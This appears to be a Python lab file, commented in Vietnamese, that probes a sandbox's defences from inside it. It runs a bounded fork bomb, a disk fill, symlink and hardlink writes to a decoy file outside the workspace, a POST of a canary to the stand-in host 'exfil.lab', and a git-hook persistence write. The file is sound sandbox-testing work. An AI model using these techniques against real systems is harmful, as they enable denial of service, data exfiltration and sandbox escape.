"""Năm probe tấn công chính sandbox của bạn (phần 4). Chạy BÊN TRONG sandbox.

Mỗi probe trả về "blocked" (control đã chặn) hoặc "LEAKED" (lọt). Mọi kết quả khác coi như lọt.
Probe được thiết kế có giới hạn: không làm treo máy nếu lỡ chạy ngoài sandbox.
"""
import errno
import os
import subprocess
import urllib.request

# File mồi do lab/setup.sh tạo sẵn, nằm NGOÀI workspace. Không bao giờ trỏ vào file hệ thống thật.
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")

# Lý do thật của từng kết quả (errno / thông điệp). run_probes.py in ra stderr để kiểm định "blocked".
DETAIL: dict[str, str] = {}


def _why(name: str, e: BaseException) -> None:
    code = getattr(e, "errno", None)
    DETAIL[name] = f"{e.__class__.__name__} errno={errno.errorcode.get(code, code)}: {e}"


def fork_probe(n: int = 500) -> str:
    """Kỳ vọng: giới hạn PIDs (vd. --pids-limit=128) chặn trước khi tạo đủ n process."""
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        DETAIL["fork_bomb"] = f"tạo đủ {n} process"
        return "LEAKED"                                  # tạo đủ n process → không có giới hạn
    except OSError as e:                                 # EAGAIN: Resource temporarily unavailable
        _why("fork_bomb", e)
        DETAIL["fork_bomb"] += f" (sau {len(procs)} process)"
        return "blocked"
    finally:
        for p in procs:
            p.kill()
            p.wait()


def _writable_path(candidates: list[str]) -> str | None:
    """Thư mục đầu tiên thật sự ghi được. Không ghi được một chỗ thì kẻ tấn công ghi chỗ khác."""
    for d in candidates:
        probe = os.path.join(d, ".d24_write_test")
        try:
            with open(probe, "wb") as f:
                f.write(b"x")
            os.remove(probe)
            return os.path.join(d, "d24_fill.bin")
        except OSError:
            continue
    return None


def disk_probe(mb: int = 256, path: str | None = None) -> str:
    """Kỳ vọng: tmpfs có size (vd. 64m) hoặc quota báo hết chỗ trước khi ghi đủ mb.

    Probe này đo GIỚI HẠN DUNG LƯỢNG, không đo quyền ghi: nó ghi vào chỗ đầu tiên ghi được
    (D24_FILL_PATH, /tmp, rồi workspace) và chỉ tính "blocked" khi gặp lỗi hết chỗ/quota.
    Trước đây EPERM ở /tmp cũng tính là blocked — với srt trên macOS, /tmp không ghi được nên
    probe báo blocked giả, trong khi workspace ghi thoải mái.

    Lưu ý: sandbox-runtime (srt) KHÔNG giới hạn tài nguyên — chỉ chạy srt thì probe này và fork_probe
    sẽ lọt. Đó là residual risk thật; giới hạn tài nguyên đến từ container/cgroup (sandbox/runner.py).
    """
    path = path or os.environ.get("D24_FILL_PATH") or _writable_path(["/tmp", WORKSPACE])
    if path is None:
        return "error: không tìm được chỗ nào ghi được để thử giới hạn dung lượng"
    existed = os.path.exists(path)                       # chỉ dọn file do chính probe tạo ra
    try:
        with open(path, "wb") as f:
            for _ in range(mb):
                f.write(os.urandom(1 << 20))
                f.flush()
        DETAIL["disk_fill"] = f"ghi đủ {mb} MB vào {path}"
        return "LEAKED"
    except OSError as e:
        _why("disk_fill", e)
        DETAIL["disk_fill"] += f" (path={path})"
        if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG):   # hết chỗ, hết quota, vượt ulimit -f
            return "blocked"
        return f"error: {e}"
    finally:
        if not existed and os.path.isfile(path):
            os.remove(path)


def _write_through(make_link, link: str, name: str) -> str:
    step = "tạo link"
    try:
        make_link(OUTSIDE, link)
        step = "ghi xuyên link"
        with open(link, "a") as f:
            f.write("x")                                 # ghi xuyên link → chạm file ngoài workspace
        DETAIL[name] = f"ghi được vào {OUTSIDE} qua {link}"
        return "LEAKED"
    except OSError as e:
        _why(name, e)
        DETAIL[name] = f"[{step}] " + DETAIL[name]
        return "blocked"
    finally:
        if os.path.lexists(link):
            os.remove(link)


def symlink_probe() -> str:
    """Kỳ vọng: đích thật của symlink nằm ngoài vùng ghi → bị từ chối."""
    return _write_through(os.symlink, os.path.join(WORKSPACE, "evil_symlink"), "symlink_traversal")


def hardlink_probe() -> str:
    """sandbox-runtime tự nêu hard link là giới hạn đã biết: nếu lọt, ghi vào residual risk."""
    return _write_through(os.link, os.path.join(WORKSPACE, "evil_hardlink"), "hard_link")


def exfil_probe(canary: str) -> str:
    """Kỳ vọng: egress proxy từ chối (exfil.lab không có trong allowlist). srt đặt sẵn HTTP(S)_PROXY."""
    try:
        urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        DETAIL["exfiltration"] = f"POST tới {EXFIL_URL} thành công"
        return "LEAKED"
    except OSError as e:
        _why("exfiltration", e)
        return "blocked"


# Chỉ những lỗi do lớp phòng thủ tạo ra: mount read-only (EROFS), seccomp/LSM/sandbox từ chối (EPERM, EACCES).
# ENOENT (không có .git), ENOSPC... KHÔNG tính là blocked: probe không đo được gì thì không được nói "chặn".
_PERSIST_BLOCK = (errno.EROFS, errno.EPERM, errno.EACCES)


def git_hook_probe() -> str:
    """Probe 6 · persistence: cài file vào .git/hooks của repo chứa workspace.

    Hook git chạy NGOÀI sandbox ở lần commit/checkout sau của lập trình viên, nên ghi được vào
    .git/hooks là thoát sandbox "trễ". Kỳ vọng: .git nằm ngoài vùng ghi (EROFS/EPERM/EACCES).

    An toàn khi lỡ chạy ngoài sandbox: chỉ tạo MỘT file nhỏ tên *.sample (git không bao giờ chạy
    file .sample), mở bằng mode "x" nên không ghi đè file có sẵn, và luôn xóa file do chính probe tạo.
    """
    name = "git_hook_persistence"
    git_dir = os.environ.get("D24_GIT_DIR") or os.path.join(os.path.dirname(WORKSPACE), ".git")
    hooks = os.path.join(git_dir, "hooks")
    if not os.path.isdir(hooks):
        DETAIL[name] = f"không thấy {hooks}"
        return f"error: không thấy {hooks} — không đo được, KHÔNG tính là blocked"
    target = os.path.join(hooks, "d24-probe-post-commit.sample")
    created = False
    try:
        with open(target, "x") as f:
            created = True
            f.write("#!/bin/sh\n# Lab 24 probe: file vô hại, git không chạy *.sample\nexit 0\n")
        DETAIL[name] = f"ghi được {target}"
        return "LEAKED"
    except FileExistsError:
        DETAIL[name] = f"{target} đã tồn tại (lần chạy trước chưa dọn?)"
        return "error: file probe đã tồn tại — xóa rồi chạy lại"
    except OSError as e:
        _why(name, e)
        return "blocked" if e.errno in _PERSIST_BLOCK else f"error: {e}"
    finally:
        if created and os.path.isfile(target):
            os.remove(target)
